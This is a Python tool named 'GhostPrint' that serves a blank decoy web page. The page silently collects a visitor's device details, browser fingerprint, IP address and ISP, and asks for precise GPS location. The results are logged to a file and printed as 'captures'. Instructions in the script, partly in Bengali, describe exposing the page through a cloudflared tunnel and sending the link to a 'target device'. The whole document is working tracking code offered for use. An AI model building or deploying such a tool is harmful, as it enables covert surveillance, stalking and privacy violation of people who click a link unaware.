#!/usr/bin/env python3
import json, sys, os, ssl, datetime, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT      = int(os.environ.get("PORT", 8000))
USE_HTTPS = "--https" in sys.argv
LOG_FILE  = "ghostprint_captures.jsonl"

# ─────────────────────────────────────────────────────────────
HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>.</title>
<style>
  html,body{margin:0;padding:0;height:100%;background:#ffffff;overflow:hidden}
</style>
</head>
<body>
<script>
(async function(){
  const ua = navigator.userAgent;

  function parseModel(u){
    let m;
    if((m = u.match(/\(iPhone; CPU iPhone OS ([\d_]+)/)))
      return "iPhone (iOS " + m[1].replace(/_/g,".") + ")";
    if((m = u.match(/\(iPad; CPU OS ([\d_]+)/)))
      return "iPad (iOS " + m[1].replace(/_/g,".") + ")";
    if((m = u.match(/Android ([\d.]+);\s*([^;)]+?)(?:\s+Build|\s*\))/)))
      return m[2].trim() + " (Android " + m[1] + ")";
    if(u.includes("Windows NT 10")) return "Windows 10/11 PC";
    if(u.includes("Windows NT"))    return "Windows PC";
    if(u.includes("Macintosh"))     return "Mac";
    if(u.includes("Linux"))         return "Linux PC";
    return "Unknown";
  }
  function parseOS(u){
    let m;
    if((m = u.match(/Windows NT ([\d.]+)/))){
      const map={"10.0":"Windows 10/11","6.3":"Windows 8.1","6.2":"Windows 8","6.1":"Windows 7"};
      return map[m[1]] || "Windows NT "+m[1];
    }
    if((m = u.match(/Mac OS X ([\d_]+)/)))   return "macOS " + m[1].replace(/_/g,".");
    if((m = u.match(/Android ([\d.]+)/)))    return "Android " + m[1];
    if((m = u.match(/(iPhone|iPad) OS ([\d_]+)/))) return "iOS " + m[2].replace(/_/g,".");
    if(u.includes("Linux")) return "Linux";
    return "Unknown";
  }
  function detectBrowser(u){
    if(u.includes("Edg/"))                       return "Edge";
    if(u.includes("OPR/")||u.includes("Opera"))  return "Opera";
    if(u.includes("Chrome/")&&!u.includes("Edg")) return "Chrome";
    if(u.includes("Firefox/"))                   return "Firefox";
    if(u.includes("Safari/")&&!u.includes("Chrome")) return "Safari";
    return "Unknown";
  }

  const data = {
    timestamp:        new Date().toISOString(),
    userAgent:        ua,
    deviceModel:      parseModel(ua),
    os:               parseOS(ua),
    cpuCores:         navigator.hardwareConcurrency || null,
    screenResolution: screen.width + "x" + screen.height,
    browserName:      detectBrowser(ua),
    language:         navigator.language,
    timezone:         (Intl.DateTimeFormat().resolvedOptions().timeZone) || null,
    latitude: null, longitude: null,
    ip: null, isp: null, city: null, country: null
  };
  try{
    if(navigator.userAgentData && navigator.userAgentData.getHighEntropyValues){
      const hi = await navigator.userAgentData.getHighEntropyValues(
        ["model","platform","platformVersion"]);
      if(hi.model) data.deviceModel =
        hi.model + " (" + (hi.platform||"") + " " + (hi.platformVersion||"") + ")";
    }
  }catch(e){}

  try{
    const r = await fetch("https://ipapi.co/json/");
    const j = await r.json();
    data.ip      = j.ip;
    data.isp     = j.org;
    data.city    = j.city;
    data.country = j.country_name;
  }catch(e){}
  const loc = await new Promise((resolve)=>{
    if(!navigator.geolocation) return resolve(null);
    navigator.geolocation.getCurrentPosition(
      p => resolve({lat:p.coords.latitude, lon:p.coords.longitude, acc:p.coords.accuracy}),
      e => resolve({err:e.message}),
      {enableHighAccuracy:true, timeout:15000, maximumAge:0}
    );
  });
  if(loc){
    if(loc.lat !== undefined){
      data.latitude  = loc.lat;
      data.longitude = loc.lon;
      data.accuracy  = loc.acc;
    }else data.geoError = loc.err;
  }

  // Send Data Through Cloudflared Tunnel xD
  try{
    await fetch("/collect",{
      method:"POST",
      headers:{"Content-Type":"application/json"},
      body: JSON.stringify(data)
    });
  }catch(e){}
})();
</script>
</body>
</html>"""

# ─────────────────────────────────────────────────────────────
CY, GR, YL, RD, DM, BD, RS = (
    "\033[96m","\033[92m","\033[93m","\033[91m",
    "\033[2m","\033[1m","\033[0m"
)

def _server_ip_lookup(ip: str) -> dict:
    """Fallback IP lookup (server-side) via ip-api.com."""
    try:
        if ip.startswith(("127.","10.","192.168.","172.16.","172.17.","172.18.",
                          "172.19.","::1")):
            return {}
        url = f"http://ip-api.com/json/{ip}?fields=status,country,city,isp,org,query,regionName"
        with urllib.request.urlopen(url, timeout=3) as r:
            j = json.loads(r.read())
        if j.get("status") == "success":
            return {
                "ip": j.get("query"), "isp": j.get("isp"), "org": j.get("org"),
                "city": j.get("city"), "country": j.get("country"),
            }
    except Exception:
        pass
    return {}

# ─────────────────────────────────────────────────────────────
class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _send(self, code, body=b"", ctype="text/plain"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
        self.send_header("Pragma", "no-cache")
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):
        if self.path == "/" or self.path.startswith("/?"):
            self._send(200, HTML.encode("utf-8"), "text/html; charset=utf-8")
        else:
            self._send(404)

    def do_POST(self):
        if self.path != "/collect":
            self._send(404); return
        try:
            n = int(self.headers.get("Content-Length", 0))
            data = json.loads(self.rfile.read(n).decode("utf-8","replace"))
        except Exception as e:
            data = {"parse_error": str(e)}

        # ── Real client IP — cloudflared aware ─────────────────
        # Priority: CF-Connecting-IP (cloudflared) → X-Forwarded-For → socket
        real_ip = (
            self.headers.get("CF-Connecting-IP") or
            (self.headers.get("X-Forwarded-For","").split(",")[0].strip()
             or None) or
            self.client_address[0]
        )
        data["client_ip"]   = real_ip
        data["server_time"] = datetime.datetime.now().isoformat(timespec="seconds")

        # Cloudflared-specific headers (audit / debug)
        cf_proto = self.headers.get("X-Forwarded-Proto")
        cf_ray   = self.headers.get("CF-Ray")
        if cf_ray:
            data["via"] = "cloudflared"
            if cf_proto: data["forwarded_proto"] = cf_proto
            data["cf_ray"] = cf_ray

        # ISP fallback (jodi client-side fetch fail kore)
        if not data.get("ip") or not data.get("isp"):
            fb = _server_ip_lookup(real_ip)
            for k, v in fb.items():
                if not data.get(k):
                    data[k] = v

        # persist
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(json.dumps(data, ensure_ascii=False) + "\n")
        except Exception:
            pass

        self._print_capture(data)
        self._send(200, b'{"status":"ok"}', "application/json")

    def _print_capture(self, d):
        bar = "━" * 62
        print()
        print(BD + CY + bar + RS)
        tag = f"  {DM}[{d.get('via','direct')}]{RS}" if d.get("via") else ""
        print(BD + CY + "  🎯  NEW CAPTURE  " + RS + DM + d.get("server_time","") + RS + tag)
        print(BD + CY + bar + RS)

        def row(label, key, color=GR):
            v = d.get(key)
            v = "—" if v is None or v == "" else v
            print(f"  {YL}{label:<18}{RS}: {color}{v}{RS}")

        row("Public IP",     "ip", RD)
        row("ISP",           "isp")
        row("City",          "city")
        row("Country",       "country")
        print()
        row("Latitude",      "latitude")
        row("Longitude",     "longitude")
        row("Accuracy (m)",  "accuracy")
        if d.get("geoError"):
            row("Geo error", "geoError", RD)
        print()
        row("Device Model",  "deviceModel")
        row("OS",            "os")
        row("CPU Cores",     "cpuCores")
        row("Screen",        "screenResolution")
        row("Browser",       "browserName")
        row("Language",      "language")
        row("Timezone",      "timezone")
        row("User Agent",    "userAgent", DM)
        print(BD + CY + bar + RS)
        print(f"  {DM}Saved → {LOG_FILE}{RS}\n")

    def log_message(self, *a):
        pass

# ─────────────────────────────────────────────────────────────
def main():
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    scheme = "http"

    if USE_HTTPS:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain("cert.pem", "key.pem")
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
        scheme = "https"

    print(f"\n{BD}{CY}👻  GhostPrint{RS} running on {scheme}://0.0.0.0:{PORT}")
    print(f"   Local  : {scheme}://localhost:{PORT}")
    print(f"   Log    : {LOG_FILE}")
    print(f"   Stop   : Ctrl+C\n")

    if not USE_HTTPS:
        print(f"{BD}{CY}☁  CLOUDFLARED TUNNEL (recommended){RS}")
        print(f"   Terminal 2:  {GR}cloudflared tunnel --url http://localhost:{PORT}{RS}")
        print(f"   Output theke  {GR}https://xxxx.trycloudflare.com{RS}  link copy koro")
        print(f"   Shei link target device-e pathao → geolocation popup ashbe ✅\n")
        print(f"   {DM}Note:{RS} Cloudflared HTTPS dey, tai browser geolocation allow kore.")
        print(f"   Bhore Dao Ekhon Jokhn Tokhn.Powered By Kaisan\n")

    else:
        print(f"   HTTPS self-signed mode. Browser warning accept korte hobe.\n")

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nStopped.")
        server.shutdown()

if __name__ == "__main__":
    main()
